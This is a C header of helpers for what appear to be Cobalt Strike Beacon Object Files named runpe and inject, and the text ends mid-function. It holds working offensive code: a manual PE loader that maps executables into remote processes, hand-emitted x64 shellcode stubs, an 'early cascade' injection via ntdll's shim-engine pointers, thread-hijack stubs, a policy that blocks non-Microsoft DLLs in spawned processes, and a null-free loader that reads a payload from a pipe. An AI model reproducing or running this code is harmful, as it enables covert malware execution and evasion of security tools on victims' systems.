/* bof_util.h — shared no-CRT helpers for runpe.x64.o and inject.x64.o */
#ifndef RUNPE_BOF_UTIL_H
#define RUNPE_BOF_UTIL_H

#include <windows.h>

__declspec(dllimport) void BeaconPrintf(int type, const char *fmt, ...);
__declspec(dllimport) void BeaconOutput(int type, const char *data, int len);
__declspec(dllimport) LONG WINAPI NtQueryInformationProcess(HANDLE, ULONG, PVOID, ULONG, PULONG);

typedef struct _PBI {
    ULONG_PTR ExitStatus; PVOID PebBaseAddress; ULONG_PTR AffinityMask;
    LONG BasePriority; ULONG_PTR UniqueProcessId; ULONG_PTR InheritedFromUniqueProcessId;
} PBI;

typedef NTSTATUS (NTAPI *fnNtMapViewOfSection)(HANDLE, HANDLE, PVOID *, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, ULONG, ULONG, ULONG);
typedef NTSTATUS (NTAPI *fnNtUnmapViewOfSection)(HANDLE, PVOID);
typedef NTSTATUS (NTAPI *fnNtQueueApcThread)(HANDLE, PVOID, PVOID, PVOID, PVOID);
typedef NTSTATUS (NTAPI *fnNtCreateThreadEx)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);

static void xcopy(void *dst, const void *src, size_t n) {
    unsigned char *d = (unsigned char *)dst; const unsigned char *s = (const unsigned char *)src;
    while (n--) *d++ = *s++;
}
static void xzero(void *dst, size_t n) {
    unsigned char *d = (unsigned char *)dst;
    while (n--) *d++ = 0;
}
static unsigned short rd16(const unsigned char *p) { unsigned short v; xcopy(&v, p, 2); return v; }
static DWORD rd32(const unsigned char *p) { DWORD v; xcopy(&v, p, 4); return v; }
static unsigned long long rd64(const unsigned char *p) { unsigned long long v; xcopy(&v, p, 8); return v; }
static void wr32(unsigned char *p, DWORD v) { xcopy(p, &v, 4); }
static void wr64(unsigned char *p, unsigned long long v) { xcopy(p, &v, 8); }
static size_t xstrlen(const char *s) { size_t n = 0; while (s[n]) n++; return n; }
static int str_has(const char *s, const char *sub) {
    for (const char *p = s; *p; p++) {
        const char *a = p, *b = sub;
        while (*b && *a == *b) { a++; b++; }
        if (!*b) return 1;
    }
    return 0;
}
static int str_eq(const char *a, const char *b) {
    while (*a && *a == *b) { a++; b++; }
    return *a == *b;
}

static unsigned char *next_field(unsigned char **cur, unsigned char *end, DWORD *outLen) {
    if ((size_t)(end - *cur) < 4) return NULL;
    DWORD l = rd32(*cur); *cur += 4;
    if ((size_t)(end - *cur) < (size_t)l) return NULL;
    *outLen = l;
    unsigned char *r = *cur; *cur += l;
    return r;
}

static int rva_to_off(unsigned char *pe, int rva, int nsec, int secOff) {
    for (int i = 0; i < nsec; i++) {
        int s = secOff + i * 40;
        int va = (int)rd32(pe + s + 12), rawSz = (int)rd32(pe + s + 16), vsz = (int)rd32(pe + s + 8);
        int sz = rawSz > vsz ? rawSz : vsz;
        if (rva >= va && rva < va + sz) return (int)rd32(pe + s + 20) + (rva - va);
    }
    return rva;
}

static void *nt_exp(const char *name) {
    HMODULE hm = GetModuleHandleA("ntdll.dll");
    if (!hm) hm = LoadLibraryA("ntdll.dll");
    return hm ? (void *)GetProcAddress(hm, name) : NULL;
}

static unsigned long long rotr64(unsigned long long v, unsigned s) {
    s &= 63;
    return s ? ((v >> s) | (v << (64 - s))) : v;
}

/* Find g_pfnSE_DllLoaded (.mrdata) and g_ShimsEnabled (.data) in local ntdll.
 * Local and remote process share ntdll RVA and ASLR base on the same boot. */
static int find_cascade_addrs(unsigned long long *outDllLoaded, unsigned long long *outShims) {
    unsigned char *nt = (unsigned char *)GetModuleHandleA("ntdll.dll");
    if (!nt) return 0;
    DWORD ntOff = rd32(nt + 0x3c);
    if (rd16(nt) != 0x5A4D) return 0;
    int nsec = rd16(nt + ntOff + 6);
    unsigned short szopt = rd16(nt + ntOff + 20);
    unsigned char *sec = nt + ntOff + 24 + szopt;
    int textOff = 0, nsecOff = 0, dataOff = 0; DWORD textVa = 0, textSz = 0, mrVa = 0, mrSz = 0, dVa = 0, dSz = 0;
    for (int i = 0; i < nsec; i++) {
        unsigned char *s = sec + i * 40;
        char n0 = (char)s[0], n1 = (char)s[1], n2 = (char)s[2], n3 = (char)s[3], n4 = (char)s[4];
        DWORD va = rd32(s + 12), vsz = rd32(s + 8);
        if (n0 == '.' && n1 == 't' && n2 == 'e' && n3 == 'x' && n4 == 't') { textVa = va; textSz = vsz; textOff = 1; }
        if (n0 == '.' && n1 == 'm' && n2 == 'r' && n3 == 'd' && n4 == 'a') { mrVa = va; mrSz = vsz; nsecOff = 1; }
        if (n0 == '.' && n1 == 'd' && n2 == 'a' && n3 == 't' && n4 == 'a') { dVa = va; dSz = vsz; dataOff = 1; }
    }
    if (!textOff || !nsecOff || !dataOff) return 0;

    static const unsigned char pat1[] = { 0x8B, 0x14, 0x25, 0x30, 0x03, 0xFE, 0x7F, 0x8B, 0xC2, 0x48, 0x8B, 0x3D };
    unsigned char *tstart = nt + textVa;
    DWORD relPos = 0; int found = 0;
    for (DWORD i = 0; i + sizeof(pat1) + 4 < textSz; i++) {
        int m = 1;
        for (int k = 0; k < (int)sizeof(pat1); k++) if (tstart[i + k] != pat1[k]) { m = 0; break; }
        if (!m) continue;
        DWORD rp = i + sizeof(pat1);
        if (tstart[rp + 3] == 0x00) {
            int rel = (int)rd32(tstart + rp);
            unsigned long long target = (unsigned long long)(ULONG_PTR)(tstart + rp + 4 + rel);
            unsigned long long lo = (unsigned long long)(ULONG_PTR)(nt + mrVa), hi = lo + mrSz;
            if (target >= lo && target < hi) { relPos = rp; found = 1; break; }
        }
    }
    if (!found) return 0;

    unsigned long long pDllLoaded = (unsigned long long)(ULONG_PTR)(nt + textVa + relPos + 4 + (int)rd32(tstart + relPos));
    unsigned long long shims = 0;
    const unsigned char pA[2] = { 0xc6, 0x05 };
    const unsigned char pB[3] = { 0x44, 0x38, 0x25 };
    for (int pass = 0; pass < 2 && !shims; pass++) {
        const unsigned char *pp = pass == 0 ? pA : pB;
        int plen = pass == 0 ? 2 : 3;
        for (int delta = -0xFF; delta < 0xFF && !shims; delta++) {
            unsigned char *p = tstart + relPos + delta;
            int m = 1;
            for (int k = 0; k < plen; k++) if (p[k] != pp[k]) { m = 0; break; }
            if (!m || p[plen + 3] != 0x00) continue;
            /* c6 05 disp32 imm8 (7 bytes, imm8 must be 1) vs 44 38 25 disp32 (7 bytes) */
            if (plen == 2 && p[plen + 4] != 1) continue;
            int rel = (int)rd32(p + plen);
            unsigned long long target = (unsigned long long)(ULONG_PTR)(p + plen + (plen == 2 ? 5 : 4) + rel);
            unsigned long long lo = (unsigned long long)(ULONG_PTR)(nt + dVa), hi = lo + dSz;
            if (target >= lo && target < hi) shims = target;
        }
    }
    if (!shims) return 0;
    *outDllLoaded = pDllLoaded;
    *outShims = shims;
    return 1;
}

static unsigned long long encode_sys_ptr(unsigned long long ptr) {
    ULONG cookie = *(volatile ULONG *)(ULONG_PTR)0x7FFE0330;
    return rotr64((unsigned long long)cookie ^ ptr, cookie & 0x3F);
}

/* Tiny byte-code emitter */
typedef struct _EMIT { unsigned char *p; int n; } EMIT;
static void e8(EMIT *e, unsigned char b) { e->p[e->n++] = b; }
static void e32(EMIT *e, DWORD v) { e->p[e->n++] = v & 0xFF; e->p[e->n++] = (v >> 8) & 0xFF; e->p[e->n++] = (v >> 16) & 0xFF; e->p[e->n++] = (v >> 24) & 0xFF; }
static void e64(EMIT *e, unsigned long long v) { e32(e, (DWORD)(v & 0xFFFFFFFFu)); e32(e, (DWORD)(v >> 32)); }
static void ebytes(EMIT *e, const unsigned char *b, int n) { for (int i = 0; i < n; i++) e8(e, b[i]); }
static void e_mov_reg64(EMIT *e, int reg /*0=rax,1=rcx,2=rdx,3=rbx,5=rbp,8=r8*/, unsigned long long val) {
    if (reg >= 8) { e8(e, 0x49); e8(e, 0xB8 + (reg - 8)); }
    else { e8(e, 0x48); e8(e, 0xB8 + reg); }
    e64(e, val);
}

/* Runs inside target process (via APC or main thread RIP):
 * registers .pdata via RtlAddFunctionTable, calls TLS callbacks (DLL_PROCESS_ATTACH=1),
 * then tail-jumps to EXE entry point. Stack stays 16-byte aligned for every call. */
static void e_trace(EMIT *e, unsigned long long traceVA, unsigned int stage) {
    if (!traceVA) return;
    e8(e, 0x48); e8(e, 0xB8); e64(e, traceVA);       /* movabs rax, traceVA */
    e8(e, 0xC7); e8(e, 0x00); e32(e, stage);        /* mov dword [rax], stage */
}

/* Runs inside target process:
 * 1) LoadLibraryA for each imported DLL in target process (system ASLR bases shared)
 * 2) RtlAddFunctionTable for .pdata
 * 3) TLS callbacks (DLL_PROCESS_ATTACH)
 * 4) tail-jump EntryPoint. Nonvolatile regs saved; rsp 16-aligned at calls. */
static int build_bootstrap_stub(unsigned char *dst,
        unsigned long long pdataVA, unsigned long long pdataCount,
        unsigned long long rtlAddFT, unsigned long long imageBase,
        unsigned long long cbArrayVA, unsigned long long cbCount,
        unsigned long long epVA, unsigned long long traceVA,
        unsigned long long loadLibraryVA, unsigned long long dllArrayVA, unsigned long long dllCount)
{
    EMIT e = { dst, 0 };
    /* push rbx; push r12; push r13; sub rsp, 0x20 */
    ebytes(&e, (const unsigned char *)"\x53\x41\x54\x41\x55\x48\x83\xEC\x20", 9);
    e_trace(&e, traceVA, 1);

    /* DLL load loop: rbx = ptr to dll name VAs, r13 = count */
    e_mov_reg64(&e, 3, dllArrayVA);
    e8(&e, 0x49); e8(&e, 0xBD); e64(&e, dllCount); /* movabs r13, dllCount (49 BD imm64) */
    ebytes(&e, (const unsigned char *)"\x4D\x85\xED", 3); /* test r13, r13 */
    ebytes(&e, (const unsigned char *)"\x74\x00", 2);
    int jzDll = e.n - 1;
    int dllLoop = e.n;
    e8(&e, 0x48); e8(&e, 0x8B); e8(&e, 0x0B); /* mov rcx, [rbx] (dll name ptr) */
    e_mov_reg64(&e, 0, loadLibraryVA);        /* movabs rax, LoadLibraryA */
    ebytes(&e, (const unsigned char *)"\xFF\xD0", 2);     /* call rax */
    ebytes(&e, (const unsigned char *)"\x48\x83\xC3\x08", 4); /* add rbx, 8 */
    ebytes(&e, (const unsigned char *)"\x49\xFF\xCD", 3); /* dec r13 */
    e8(&e, 0x75); e8(&e, (unsigned char)((dllLoop - (e.n + 1)) & 0xFF));
    e.p[jzDll] = (unsigned char)((e.n - (jzDll + 1)) & 0xFF);
    e_trace(&e, traceVA, 2);

    /* RtlAddFunctionTable */
    e_mov_reg64(&e, 1, pdataVA);
    e_mov_reg64(&e, 2, pdataCount);
    e_mov_reg64(&e, 8, imageBase);
    e_mov_reg64(&e, 0, rtlAddFT);
    ebytes(&e, (const unsigned char *)"\x48\x85\xC9", 3); /* test rcx, rcx */
    ebytes(&e, (const unsigned char *)"\x74\x00", 2);
    int jzFt = e.n - 1;
    ebytes(&e, (const unsigned char *)"\xFF\xD0", 2);     /* call rax */
    e.p[jzFt] = (unsigned char)((e.n - (jzFt + 1)) & 0xFF);
    e_trace(&e, traceVA, 3);

    /* TLS callbacks loop */
    e_mov_reg64(&e, 3, cbArrayVA);
    e8(&e, 0x49); e8(&e, 0xBC); e64(&e, cbCount); /* movabs r12, cbCount */
    ebytes(&e, (const unsigned char *)"\x4D\x85\xE4", 3); /* test r12, r12 */
    ebytes(&e, (const unsigned char *)"\x74\x00", 2);
    int jzTls = e.n - 1;
    int tlsLoop = e.n;
    e_mov_reg64(&e, 1, imageBase);
    ebytes(&e, (const unsigned char *)"\xBA\x01\x00\x00\x00", 5); /* mov edx, 1 */
    ebytes(&e, (const unsigned char *)"\x4D\x31\xC0", 3); /* xor r8, r8 */
    ebytes(&e, (const unsigned char *)"\x48\x8B\x03", 3); /* mov rax, [rbx] */
    ebytes(&e, (const unsigned char *)"\xFF\xD0", 2);     /* call rax */
    ebytes(&e, (const unsigned char *)"\x48\x83\xC3\x08", 4); /* add rbx, 8 */
    ebytes(&e, (const unsigned char *)"\x49\xFF\xCC", 3); /* dec r12 */
    e8(&e, 0x75); e8(&e, (unsigned char)((tlsLoop - (e.n + 1)) & 0xFF));
    e_trace(&e, traceVA, 4);
    e.p[jzTls] = (unsigned char)((e.n - (jzTls + 1)) & 0xFF);

    /* epilogue + tail jmp EP */
    e_trace(&e, traceVA, 5);
    ebytes(&e, (const unsigned char *)"\x48\x83\xC4\x20\x41\x5D\x41\x5C\x5B", 9);
    e_mov_reg64(&e, 0, epVA);
    ebytes(&e, (const unsigned char *)"\xFF\xE0", 2);
    return e.n;
}

/* Runs inside target process at g_pfnSE_DllLoaded:
 * immediately sets g_ShimsEnabled=0, queues APC on its OWN thread (-2) -> intra-process APC,
 * then returns cleanly (0). */
static int build_cascade_stub(unsigned char *dst, unsigned long long shimsEnabled,
        unsigned long long apcRoutine, unsigned long long ntQueueApcThread, unsigned long long traceVA)
{
    EMIT e = { dst, 0 };
    e8(&e, 0x55);                                  /* push rbp */
    ebytes(&e, (const unsigned char *)"\x48\x89\xE5", 3); /* mov rbp, rsp */
    ebytes(&e, (const unsigned char *)"\x48\x83\xE4\xF0", 4); /* and rsp, -16 */
    ebytes(&e, (const unsigned char *)"\x48\x83\xEC\x30", 4); /* sub rsp, 0x30 */
    e_trace(&e, traceVA, 10);
    e_mov_reg64(&e, 0, shimsEnabled);              /* movabs rax, shims */
    ebytes(&e, (const unsigned char *)"\xC6\x00\x00", 3);     /* mov byte [rax], 0 */
    ebytes(&e, (const unsigned char *)"\x48\xC7\xC1\xFE\xFF\xFF\xFF", 7); /* mov rcx, -2 */
    e_mov_reg64(&e, 2, apcRoutine);                /* movabs rdx, apcRoutine */
    ebytes(&e, (const unsigned char *)"\x45\x31\xC0", 3);     /* xor r8d, r8d */
    ebytes(&e, (const unsigned char *)"\x45\x31\xC9", 3);     /* xor r9d, r9d */
    ebytes(&e, (const unsigned char *)"\x48\xC7\x44\x24\x20\x00\x00\x00\x00", 9); /* mov qword [rsp+0x20], 0 */
    e_mov_reg64(&e, 0, ntQueueApcThread);          /* movabs rax, NtQueueApcThread */
    ebytes(&e, (const unsigned char *)"\xFF\xD0", 2); /* call rax */
    if (traceVA) {
        e8(&e, 0x48); e8(&e, 0xB9); e64(&e, traceVA + 4); /* movabs rcx, traceVA+4 */
        e8(&e, 0x89); e8(&e, 0x01);                        /* mov [rcx], eax */
    }
    e_trace(&e, traceVA, 11);
    ebytes(&e, (const unsigned char *)"\x48\x89\xEC", 3); /* mov rsp, rbp */
    ebytes(&e, (const unsigned char *)"\x5D\x31\xC0\xC3", 4); /* pop rbp; xor eax,eax; ret */
    return e.n;
}

/* Map a fresh pagefile-backed section in local + remote process.
 * On success returns section handle and sets *lview / *rview (or NULL on fallback). */
static HANDLE map_section_pair(HANDLE hProc, size_t totalSize, void **lview, void **rview) {
    *lview = NULL; *rview = NULL;
    HANDLE hSec = CreateFileMappingA(INVALID_HANDLE_VALUE, NULL, PAGE_EXECUTE_READWRITE,
        (DWORD)((unsigned long long)totalSize >> 32), (DWORD)(totalSize & 0xFFFFFFFFu), NULL);
    if (!hSec) return NULL;
    void *lv = MapViewOfFile(hSec, FILE_MAP_ALL_ACCESS, 0, 0, totalSize);
    if (!lv) { CloseHandle(hSec); return NULL; }
    fnNtMapViewOfSection ntMap = (fnNtMapViewOfSection)nt_exp("NtMapViewOfSection");
    void *rv = NULL; SIZE_T vsz = totalSize;
    NTSTATUS st = ntMap ? ntMap(hSec, hProc, &rv, 0, 0, NULL, &vsz, 2 /*ViewUnmap*/, 0, PAGE_EXECUTE_READWRITE) : -1;
    if (!ntMap || st < 0 || !rv) {
        UnmapViewOfFile(lv); CloseHandle(hSec);
        return NULL;
    }
    *lview = lv; *rview = rv;
    return hSec;
}

/* Map EXE sections into lview, apply relocs and IAT. Returns pdataRva/count & callbacks via out params. */
struct map_info {
    unsigned long long prefBase, epVA;
    DWORD sizeImg, pdataRva, pdataSz;
    unsigned long long cbAddrs[64];
    int cbCount;
    int relocFix, iatFix, iatMiss;
};

static int build_image(unsigned char *pe, int peLen, unsigned char *img, unsigned long long remoteBase, struct map_info *mi) {
    if (peLen < 1024 || rd16(pe) != 0x5A4D) return -1;
    int ntOff = (int)rd32(pe + 0x3C);
    unsigned char *nt = pe + ntOff;
    if (rd32(nt) != IMAGE_NT_SIGNATURE || rd16(nt + 24) != 0x20B) return -2;
    mi->prefBase = rd64(nt + 24 + 24);
    mi->epVA = remoteBase + rd32(nt + 24 + 16);
    mi->sizeImg = rd32(nt + 24 + 56);
    DWORD sizeHdr = rd32(nt + 24 + 60);
    int nsec = rd16(nt + 6);
    unsigned short szopt = rd16(nt + 20);
    unsigned char *sec = nt + 24 + szopt;
    int secOff = (int)(sec - pe);

    if (sizeHdr <= mi->sizeImg) xcopy(img, pe, sizeHdr);
    for (int i = 0; i < nsec; i++) {
        unsigned char *s = sec + i * 40;
        DWORD va = rd32(s + 12), rawSz = rd32(s + 16), vsz = rd32(s + 8), ptrRaw = rd32(s + 20);
        if (rawSz > 0 && va + rawSz <= mi->sizeImg && (unsigned long long)ptrRaw + rawSz <= (unsigned long long)peLen)
            xcopy(img + va, pe + ptrRaw, rawSz);
        (void)vsz;
    }

    long long delta = (long long)(remoteBase - mi->prefBase);
    mi->relocFix = 0; mi->iatFix = 0; mi->cbCount = 0; mi->iatMiss = 0;

    DWORD relRva = rd32(nt + 24 + 112 + 5 * 8), relSz = rd32(nt + 24 + 112 + 5 * 8 + 4);
    if (delta != 0 && relRva && relRva < mi->sizeImg && relSz > 0) {
        DWORD p = 0;
        while (p + 8 <= relSz && p + 8 <= mi->sizeImg - relRva) {
            DWORD bva = rd32(img + relRva + p), bsz = rd32(img + relRva + p + 4);
            if (bsz < 8) break;
            int cnt = (int)(bsz - 8) / 2;
            for (int r = 0; r < cnt; r++) {
                unsigned short e = rd16(img + relRva + p + 8 + r * 2);
                int t = e >> 12, o = e & 0xFFF, a = bva + o;
                if (t == 10 && a + 8 <= (int)mi->sizeImg) {
                    unsigned long long v = rd64(img + a); wr64(img + a, v + (unsigned long long)delta); mi->relocFix++;
                } else if (t == 3 && a + 4 <= (int)mi->sizeImg) {
                    wr32(img + a, rd32(img + a) + (DWORD)delta); mi->relocFix++;
                }
            }
            p += bsz;
        }
    }

    DWORD impRva = rd32(nt + 24 + 112 + 1 * 8);
    if (impRva) {
        for (int d = 0; ; d++) {
            int dOff = rva_to_off(pe, (int)(impRva + d * 20), nsec, secOff);
            if (dOff < 0 || dOff + 20 > peLen) break;
            DWORD oft = rd32(pe + dOff), nameRva = rd32(pe + dOff + 12), ft = rd32(pe + dOff + 16);
            if (!nameRva || !ft) break;
            char *dll = (char *)(pe + rva_to_off(pe, (int)nameRva, nsec, secOff));
            HMODULE hm = LoadLibraryA(dll);
            if (!hm) { mi->iatMiss++; continue; }
            DWORD ilt = oft ? oft : ft;
            for (int j = 0; ; j++) {
                int tOff = rva_to_off(pe, (int)(ilt + j * 8), nsec, secOff);
                if (tOff < 0 || tOff + 8 > peLen) break;
                unsigned long long th = rd64(pe + tOff);
                if (!th) break;
                FARPROC fp;
                if (th & 0x8000000000000000ULL) fp = GetProcAddress(hm, (LPCSTR)(ULONG_PTR)(th & 0xFFFF));
                else fp = GetProcAddress(hm, (char *)(pe + rva_to_off(pe, (int)th, nsec, secOff) + 2));
                DWORD dst = ft + j * 8;
                if (fp && dst + 8 <= mi->sizeImg) { wr64(img + dst, (unsigned long long)(ULONG_PTR)fp); mi->iatFix++; }
            }
        }
    }

    /* TLS directory: collect relocated callback addresses into our own array */
    DWORD tlsRva = rd32(nt + 24 + 112 + 9 * 8);
    mi->pdataRva = rd32(nt + 24 + 112 + 3 * 8);
    mi->pdataSz  = rd32(nt + 24 + 112 + 3 * 8 + 4);
    if (tlsRva) {
        int tOff = rva_to_off(pe, (int)tlsRva, nsec, secOff);
        if (tOff >= 0 && tOff + 40 <= peLen) {
            unsigned long long cbVA = rd64(pe + tOff + 24); /* AddressOfCallBacks is VA */
            if (cbVA > mi->prefBase) {
                DWORD cbRva = (DWORD)(cbVA - mi->prefBase);
                int cOff = rva_to_off(pe, (int)cbRva, nsec, secOff);
                for (int i = 0; i < 64 && cOff + i * 8 + 8 <= peLen; i++) {
                    unsigned long long fnVA = rd64(pe + cOff + i * 8);
                    if (!fnVA) break;
                    mi->cbAddrs[mi->cbCount++] = fnVA + (unsigned long long)delta;
                }
            }
        }
    }
    return 0;
}

static DWORD sec_protect_from_chars(DWORD ch) {
    int exec = (ch & 0x20000000) != 0, wr = (ch & 0x80000000) != 0;
    return exec ? (wr ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ) : (wr ? PAGE_READWRITE : PAGE_READONLY);
}

static void protect_remote_sections(HANDLE hProc, unsigned char *pe, int secOff, int nsec, void *remote, DWORD sizeImg) {
    unsigned char *sec = pe + secOff;
    DWORD old = 0;
    for (int i = 0; i < nsec; i++) {
        unsigned char *s = sec + i * 40;
        DWORD va = rd32(s + 12), rawSz = rd32(s + 16), vsz = rd32(s + 8);
        DWORD sz = vsz > rawSz ? vsz : rawSz;
        if (sz == 0 || va >= sizeImg) continue;
        if (va + sz > sizeImg) sz = sizeImg - va;
        VirtualProtectEx(hProc, (unsigned char *)remote + va, sz, sec_protect_from_chars(rd32(s + 36)), &old);
    }
    VirtualProtectEx(hProc, remote, 0x1000, PAGE_READONLY, &old);
}


/* Configure STARTUPINFOEXA with non-Microsoft binaries block policy. attrBuf 256B on caller stack. */
static int setup_blockdll_a(STARTUPINFOEXA *siEx, unsigned char *attrBuf, DWORD *outFlags) {
    typedef BOOL (WINAPI *fnInitAttr)(LPPROC_THREAD_ATTRIBUTE_LIST, DWORD, DWORD, PSIZE_T);
    typedef BOOL (WINAPI *fnUpdAttr)(LPPROC_THREAD_ATTRIBUTE_LIST, DWORD, DWORD_PTR, PVOID, SIZE_T, PVOID, PSIZE_T);
    fnInitAttr initA = (fnInitAttr)(ULONG_PTR)GetProcAddress(GetModuleHandleA("kernel32.dll"), "InitializeProcThreadAttributeList");
    fnUpdAttr updA = (fnUpdAttr)(ULONG_PTR)GetProcAddress(GetModuleHandleA("kernel32.dll"), "UpdateProcThreadAttribute");
    if (!initA || !updA) return 0;
    SIZE_T attrSize = 0;
    initA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 1, 0, &attrSize);
    if (!attrSize || attrSize > 256) return 0;
    xzero(attrBuf, 256);
    if (!initA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 1, 0, &attrSize)) return 0;
    DWORD64 policy = 0x0001ULL << 44; /* BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON */
    if (!updA((LPPROC_THREAD_ATTRIBUTE_LIST)attrBuf, 0, PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY, &policy, sizeof(policy), NULL, NULL)) return 0;
    siEx->StartupInfo.cb = sizeof(STARTUPINFOEXA);
    *outFlags |= EXTENDED_STARTUPINFO_PRESENT;
    return 1;
}


/* ---------------- WTH & P3 stub emitters ---------------- */

static int build_wth_stub_once(unsigned char *dst, int shellRelFromDst, unsigned long long flagVA, int retSlotRelFromDst)
{
    EMIT e = { dst, 0 };
    e8(&e, 0x9C); /* pushf */
    ebytes(&e, (const unsigned char *)"\x50\x51\x52\x53\x55\x56\x57", 7);
    ebytes(&e, (const unsigned char *)"\x41\x50\x41\x51\x41\x52\x41\x53\x41\x54\x41\x55\x41\x56\x41\x57", 16);
    /* atomic once: movabs rax, flagVA; mov ecx, 1; lock xchg [rax], ecx; test ecx,ecx; jnz skipCall */
    ebytes(&e, (const unsigned char *)"\x48\xB8", 2); e64(&e, flagVA);
    ebytes(&e, (const unsigned char *)"\xB9\x01\x00\x00\x00", 5);
    ebytes(&e, (const unsigned char *)"\xF0\x87\x08", 3); /* lock xchg [rax], ecx */
    ebytes(&e, (const unsigned char *)"\x85\xC9", 2);     /* test ecx, ecx */
    ebytes(&e, (const unsigned char *)"\x75\x05", 2);     /* jnz skipCall (+5 = length of call instr) */
    int callPos = e.n;
    e8(&e, 0xE8); e32(&e, (DWORD)(shellRelFromDst - (callPos + 5)));
    /* skipCall: restore regs */
    ebytes(&e, (const unsigned char *)"\x41\x5F\x41\x5E\x41\x5D\x41\x5C\x41\x5B\x41\x5A\x41\x59\x41\x58", 16);
    ebytes(&e, (const unsigned char *)"\x5F\x5E\x5D\x5B\x5A\x59\x58", 7);
    e8(&e, 0x9D); /* popf */
    int jmpPos = e.n;
    ebytes(&e, (const unsigned char *)"\xFF\x25", 2); e32(&e, (DWORD)(retSlotRelFromDst - (jmpPos + 6)));
    return e.n;
}

static void e_set_rax(EMIT *e, unsigned long long val)
{
    if (val == 0) { ebytes(e, (const unsigned char *)"\x48\x31\xC0", 3); return; }
    unsigned long long kb = 0x0101010101010101ULL;
    for (int i = 0; i < 8; i++) if (((val >> (i * 8)) & 0xFF) == 1) kb &= ~(0xFFULL << (i * 8)) | (0x02ULL << (i * 8));
    unsigned long long ka = val ^ kb;
    ebytes(e, (const unsigned char *)"\x48\xB8", 2); e64(e, ka);
    ebytes(e, (const unsigned char *)"\x49\xBF", 2); e64(e, kb);
    ebytes(e, (const unsigned char *)"\x4C\x31\xF8", 3);
}

/* Emit a 16-byte status write to stdout pipe (handle in rbx): [rsp+0x28]=magic, [rsp+0x30]=val */
static void e_status16(EMIT *e, unsigned long long magic, unsigned long long writeFileVA, int dynTotal)
{
    if (dynTotal) {
        ebytes(e, (const unsigned char *)"\x48\x8B\x44\x24\x40", 5); /* mov rax, [rsp+0x40] (totalRead) */
    } else {
        e_set_rax(e, 0);
    }
    ebytes(e, (const unsigned char *)"\x48\x89\x44\x24\x30", 5); /* mov [rsp+0x30], rax */
    e_set_rax(e, magic);
    ebytes(e, (const unsigned char *)"\x48\x89\x44\x24\x28", 5); /* mov [rsp+0x28], rax */
    ebytes(e, (const unsigned char *)"\x53\x59", 2); /* push rbx; pop rcx (stdout pipe handle) */
    ebytes(e, (const unsigned char *)"\x48\x8D\x54\x24\x28", 5); /* lea rdx, [rsp+0x28] */
    e_set_rax(e, 16); ebytes(e, (const unsigned char *)"\x50\x41\x58", 3); /* r8 = 16 */
    ebytes(e, (const unsigned char *)"\x4C\x8D\x4C\x24\x38", 5); /* lea r9, [rsp+0x38] */
    e_set_rax(e, 0); ebytes(e, (const unsigned char *)"\x48\x89\x44\x24\x20", 5); /* [rsp+0x20] = 0 */
    e_set_rax(e, writeFileVA);
    ebytes(e, (const unsigned char *)"\xFF\xD0", 2); /* call rax */
}

/* P3 null-free loader. Reports 2x16-byte status records to stdout pipe (if hStdOutput valid):
 * rec1 magic=0x50533031 -> rbx=stdout handle in [rsp+0x30]? rec1: totalRead slot = stdout handle; rec2: totalRead from pipe. */
static int build_p3_loader(unsigned char *dst, int stageBufSize,
        unsigned long long getStdHandleVA, unsigned long long virtualAllocVA,
        unsigned long long readFileVA, unsigned long long virtualProtectVA,
        unsigned long long exitThreadVA, unsigned long long writeFileVA)
{
    EMIT e = { dst, 0 };
    ebytes(&e, (const unsigned char *)"\x48\x83\xE4\xF0", 4); /* and rsp, -16 */
    ebytes(&e, (const unsigned char *)"\x48\x83\xEC\x60", 4); /* sub rsp, 0x60 */

    /* r14 = stdin pipe handle (GetStdHandle(-10)) */
    e_set_rax(&e, (unsigned long long)(-10LL)); ebytes(&e, (const unsigned char *)"\x50\x59", 2);
    e_set_rax(&e, getStdHandleVA); ebytes(&e, (const unsigned char *)"\xFF\xD0", 2);
    ebytes(&e, (const unsigned char *)"\x50\x41\x5E", 3); /* push rax; pop r14 */

    /* rbx = stdout pipe handle (GetStdHandle(-11)) */
    e_set_rax(&e, (unsigned long long)(-11LL)); ebytes(&e, (const unsigned char *)"\x50\x59", 2);
    e_set_rax(&e, getStdHandleVA); ebytes(&e, (const unsigned char *)"\xFF\xD0", 2);
    ebytes(&e, (const unsigned char *)"\x50\x5B", 2); /* push rax; pop rbx */

    e_status16(&e, 0x53544131ULL, writeFileVA, 0); /* status 1: loader started */

    /* r13 = VirtualAlloc(NULL, bufSize, 0x3000, 4) */
    ebytes(&e, (const unsigned char *)"\x48\x31\xC9", 3); /* xor rcx, rcx */
    e_set_rax(&e, (unsigned long long)stageBufSize); ebytes(&e, (const unsigned char *)"\x50\x5A", 2); /* pop rdx */
    e_set_rax(&e, 0x3000ULL); ebytes(&e, (const unsigned char *)"\x50\x41\x58", 3); /* pop r8 */
    e_set_rax(&e, 4ULL); ebytes(&e, (const unsigned char *)"\x50\x41\x59", 3); /* pop r9 */
    e_set_rax(&e, virtualAllocVA); ebytes(&e, (const unsigned char *)"\xFF\xD0", 2);
    ebytes(&e, (const unsigned char *)"\x50\x41\x5D", 3); /* push rax; pop r13 */

    e_set_rax(&e, 0); ebytes(&e, (const unsigned char *)"\x48\x89\x44\x24\x40", 5); /* totalRead = 0 */
    e_set_rax(&e, (unsigned long long)stageBufSize); ebytes(&e, (const unsigned char *)"\x48\x89\x44\x24\x50", 5);
    e_set_rax(&e, readFileVA); ebytes(&e, (const unsigned char *)"\x48\x89\x44\x24\x58", 5);

    int loopStart = e.n;
    ebytes(&e, (const unsigned char *)"\x4C\x8B\x44\x24\x50", 5); /* mov r8, [rsp+0x50] */
    ebytes(&e, (const unsigned char *)"\x4C\x2B\x44\x24\x40", 5); /* sub r8, [rsp+0x40] */
    ebytes(&e, (const unsigned char *)"\x4D\x85\xC0", 3); /* test r8, r8 */
    ebytes(&e, (const unsigned char *)"\x74\x00", 2); int jz1 = e.n - 1;

    ebytes(&e, (const unsigned char *)"\x41\x55", 2); e8(&e, 0x58); /* push r13; pop rax */
    ebytes(&e, (const unsigned char *)"\x48\x03\x44\x24\x40", 5); /* add rax, [rsp+0x40] */
